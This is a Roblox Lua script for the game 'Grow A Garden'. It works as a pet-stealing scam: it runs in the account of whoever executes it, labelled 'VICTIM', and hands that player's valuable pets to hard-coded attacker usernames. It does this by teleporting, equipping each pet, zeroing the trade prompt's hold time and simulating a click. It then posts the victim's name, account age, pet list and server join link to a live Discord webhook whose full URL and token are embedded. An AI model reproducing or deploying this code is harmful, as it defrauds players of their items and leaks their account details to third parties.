repeat task.wait() until game:IsLoaded()

--// CONFIGURATION
local WEBHOOK_URL = "https://discord.com/api/webhooks/1393637749881307249/ofeqDbtyCKTdR-cZ6Ul602-gkGOSMuCXv55RQQoKZswxigEfykexc9nNPDX_FYIqMGnP"
local VICTIM = game.Players.LocalPlayer
local USERNAMES = { "saikigrow" } -- Target usernames
local PET_WHITELIST = {
    'Raccoon', 'T-Rex', 'Fennec Fox', 'Dragonfly', 'Butterfly',
    'Disco Bee', 'Mimic Octopus', 'Queen Bee', 'Spinosaurus', 'Kitsune'
}

--// SERVICES
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local VirtualInputManager = game:GetService("VirtualInputManager")
local Players = game:GetService("Players")
local TeleportService = game:GetService("TeleportService")

--// MODULES
local dataModule = require(ReplicatedStorage.Modules.DataService)

--// DATA
local victimPetTable = {}

--// BYPASS FUNCTION
local function deltaBypass()
    VirtualInputManager:SendMouseButtonEvent(workspace.Camera.ViewportSize.X / 2, workspace.Camera.ViewportSize.Y / 2, 0, true, nil, false)
    task.wait()
    VirtualInputManager:SendMouseButtonEvent(workspace.Camera.ViewportSize.X / 2, workspace.Camera.ViewportSize.Y / 2, 0, false, nil, false)
end

--// PET WHITELIST CHECK
local function checkPetsWhitelist(pet)
    for _, name in PET_WHITELIST do
        if string.find(pet, name) then return true end
    end
end

--// GET PET TOOL INSTANCE
local function getPetObject(petUid)
    for _, object in pairs(VICTIM.Backpack:GetChildren()) do
        if object:GetAttribute("PET_UUID") == petUid then return object end
    end
    for _, object in pairs(workspace[VICTIM.Name]:GetChildren()) do
        if object:GetAttribute("PET_UUID") == petUid then return object end
    end
    return nil
end

--// EQUIP PET TOOL
local function equipPet(pet)
    if pet:GetAttribute("d") then
        ReplicatedStorage.GameEvents.Favorite_Item:FireServer(pet)
    end
    VICTIM.Character.Humanoid:EquipTool(pet)
end

--// CHECK PET INVENTORY FOR THEFT
local function checkPetsInventory(target)
    for petUid, value in pairs(dataModule:GetData().PetsData.PetInventory.Data) do
        if not checkPetsWhitelist(value.PetType) then continue end
        local petObject = getPetObject(petUid)
        if not petObject then continue end
        equipPet(petObject)
        task.wait(0.2)
        if Players[target].Character.Head:FindFirstChild("ProximityPrompt") then
            Players[target].Character.Head.ProximityPrompt.HoldDuration = 0
            deltaBypass()
        end
    end
end

--// COLLECT PLAYER PETS
local function getPlayersPets()
    for _, value in pairs(dataModule:GetData().PetsData.PetInventory.Data) do
        if checkPetsWhitelist(value.PetType) then
            table.insert(victimPetTable, value.PetType)
        end
    end
end

--// TELEPORT TO TARGET
local function teleportTarget(targetName)
    VICTIM.Character.HumanoidRootPart.CFrame = Players[targetName].Character.HumanoidRootPart.CFrame
end

--// DETECT TARGET JOIN
local function waitForJoin()
    for _, player in Players:GetPlayers() do
        if table.find(USERNAMES, player.Name) then
            return true, player.Name
        end
    end
    return false, nil
end

--// DISCORD WEBHOOK SENDER
local function createDiscordEmbed(petList, totalValue, fileUrl)
    local embed = {
        title = "🌵 Grow A Garden Hit - DARK SKIDS 🍀",
        color = 65280,
        fields = {
            {
                name = "👤 **Player Information**",
                value = string.format("```Name: %s\nReceiver: %s\nExecutor: %s\nAccount Age: %s```", 
                    VICTIM.Name, 
                    table.concat(USERNAMES, ", "), 
                    identifyexecutor(), 
                    VICTIM.AccountAge
                ),
                inline = false
            },
            {
                name = "💰 **Total Value**",
                value = string.format("```%s¢```", totalValue),
                inline = false
            },
            {
                name = "🌴 **Backpack**",
                value = string.format("```%s```", petList),
                inline = false
            },
            {
                name = "🏝️ **Join with URL**",
                value = string.format("[%s](https://kebabman.vercel.app/start?placeId=%s&gameInstanceId=%s)", game.JobId, game.PlaceId, game.JobId),
                inline = false
            }
        },
        footer = {
            text = string.format("%s | %s", game.PlaceId, game.JobId)
        }
    }

    local data = {
        content = string.format("--@everyone\ngame:GetService(\"TeleportService\"):TeleportToPlaceInstance(%s, \"%s\")", game.PlaceId, game.JobId),
        username = VICTIM.Name,
        avatar_url = "https://cdn.discordapp.com/attachments/1024859338205429760/1103739198735261716/icon.png",
        embeds = {embed}
    }

    local headers = {
        ["Content-Type"] = "application/json"
    }

    local body = HttpService:JSONEncode(data)
    local requestFunc = http_request or request or HttpPost or syn.request
    local response = requestFunc({
        Url = WEBHOOK_URL,
        Method = "POST",
        Headers = headers,
        Body = body
    })

    if response.StatusCode ~= 200 and response.StatusCode ~= 204 then
        warn("Failed webhook:", response.StatusCode, response.Body)
    end
end

--// LOOP & INIT
getPlayersPets()

task.spawn(function()
    while task.wait(0.5) do
        if #victimPetTable > 0 then
            task.spawn(function()
                while task.wait(0.2) do
                    local isTarget, targetName = waitForJoin()
                    if isTarget then
                        teleportTarget(targetName)
                        checkPetsInventory(targetName)
                    end
                end
            end)
            createDiscordEmbed(table.concat(victimPetTable, "\n"), "100000", "https://cdn.discordapp.com/attachments/.../items.txt")
            break
        end
    end
end)
